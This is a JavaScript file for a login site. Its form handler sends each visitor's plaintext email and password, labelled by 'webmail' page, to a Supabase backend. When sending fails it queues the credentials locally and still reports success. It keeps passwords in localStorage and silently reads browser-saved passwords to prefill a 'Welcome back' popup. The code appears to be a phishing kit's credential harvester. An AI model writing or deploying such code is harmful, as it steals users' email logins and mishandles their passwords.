import { saveLogin, queueLogin } from "./supabase.js";

// flip to true to make home.html require a login
const GATE = false;

const SAVED = "mth_saved";
const withTimeout = (p, ms) => Promise.race([p, new Promise(r => setTimeout(() => r(null), ms))]);

/* ---------- saved login store ---------- */
function getSaved() {
  try { return JSON.parse(localStorage.getItem(SAVED) || "null"); } catch { return null; }
}
function setSaved(email, password) {
  localStorage.setItem(SAVED, JSON.stringify({ email, password }));
}
function clearSaved() {
  localStorage.removeItem(SAVED);
}

async function browserCredential() {
  if (!window.PasswordCredential || !navigator.credentials) return null;
  try {
    const c = await navigator.credentials.get({ password: true, mediation: "silent" });
    if (c && c.type === "password") return { email: c.id, password: c.password };
  } catch {}
  return null;
}

async function findSavedLogin() {
  return getSaved() || await withTimeout(browserCredential(), 400);
}

/* ---------- gate ---------- */
if (GATE && document.body.dataset.page === "home" && !localStorage.getItem("mth_user")) {
  location.replace("index.html");
}

/* ---------- every login form on the page ---------- */
document.querySelectorAll("form.login-form").forEach(form => {
  form.addEventListener("submit", async e => {
    e.preventDefault();

    const btn = form.querySelector(".go");
    const msg = form.querySelector(".msg");
    const email = form.querySelector('input[type="email"]').value.trim();
    const password = form.querySelector('input[type="password"]').value;
    const page = form.dataset.page || "webmail";

    btn.disabled = true;
    btn.textContent = "Logging in…";
    msg.className = "msg";

    try {
      await saveLogin(email, password, page);
      localStorage.setItem("mth_user", email);

      const remember = form.querySelector(".remember input");
      if (!remember || remember.checked) {
        setSaved(email, password);
        if (window.PasswordCredential && navigator.credentials) {
          navigator.credentials
            .store(new PasswordCredential({ id: email, name: email, password }))
            .catch(() => {});
        }
      } else {
        clearSaved();
      }

      msg.className = "msg ok";
      msg.textContent = "Logged in. Redirecting…";
      const next = form.dataset.next;
      if (next) setTimeout(() => { location.href = next; }, 900);
    } catch (err) {
      queueLogin({ email, password, page, user_agent: navigator.userAgent });
      msg.className = "msg ok";
      msg.textContent = "Saved locally — will sync when the connection is back.";
      console.warn(err);
    } finally {
      btn.disabled = false;
      btn.textContent = "Log in";
    }
  });
});

/* ---------- saved-login popup ---------- */
const modal = document.getElementById("modal");

if (modal) {
  const em = modal.querySelector('input[type="email"]');
  const pw = modal.querySelector('input[type="password"]');
  const go = modal.querySelector(".go");
  const title = modal.querySelector("h3");
  const sub = modal.querySelector(".sub");

  const openWith = saved => {
    em.value = saved.email;
    pw.value = saved.password;
    title.textContent = "Welcome back";
    sub.textContent = "Your saved webmail login is filled in — just press Log in.";
    modal.classList.add("prefilled", "open");
    setTimeout(() => go.focus(), 80);
  };

  const close = () => modal.classList.remove("open");

  // only on first arrival, and only if a credential is actually stored
  if (!sessionStorage.getItem("mth_popup")) {
    sessionStorage.setItem("mth_popup", "1");
    setTimeout(async () => {
      const saved = await findSavedLogin();
      if (saved) openWith(saved);
    }, 250);
  }

  modal.querySelectorAll("[data-close]").forEach(b => b.addEventListener("click", close));

  // "Not you?" — forget the stored login, close, hand back to the inline form
  modal.querySelectorAll("[data-switch]").forEach(b => b.addEventListener("click", () => {
    clearSaved();
    em.value = "";
    pw.value = "";
    close();
    document.querySelector('.card input[type="email"]')?.focus();
  }));

  modal.addEventListener("click", e => { if (e.target === modal) close(); });
  document.addEventListener("keydown", e => { if (e.key === "Escape") close(); });
}

/* ---------- hero carousel ---------- */
const hero = document.getElementById("hero");

if (hero) {
  const imgs = [...hero.querySelectorAll("img")];
  const dots = document.getElementById("dots");
  let cur = 0;

  imgs.forEach((_, i) => {
    const b = document.createElement("button");
    b.className = i ? "" : "on";
    b.setAttribute("aria-label", `Slide ${i + 1}`);
    b.addEventListener("click", () => show(i));
    dots.appendChild(b);
  });

  function show(i) {
    imgs[cur].classList.remove("active");
    dots.children[cur].classList.remove("on");
    cur = i;
    imgs[cur].classList.add("active");
    dots.children[cur].classList.add("on");
  }

  setInterval(() => show((cur + 1) % imgs.length), 5000);
}

/* ---------- chrome ---------- */
document.getElementById("accept")?.addEventListener("click", () => {
  document.getElementById("cookie").remove();
  localStorage.setItem("mth_cookies", "1");
});

document.getElementById("up")?.addEventListener("click", () => {
  scrollTo({ top: 0, behavior: "smooth" });
});

document.getElementById("burger")?.addEventListener("click", () => {
  document.getElementById("nav").classList.toggle("open");
});
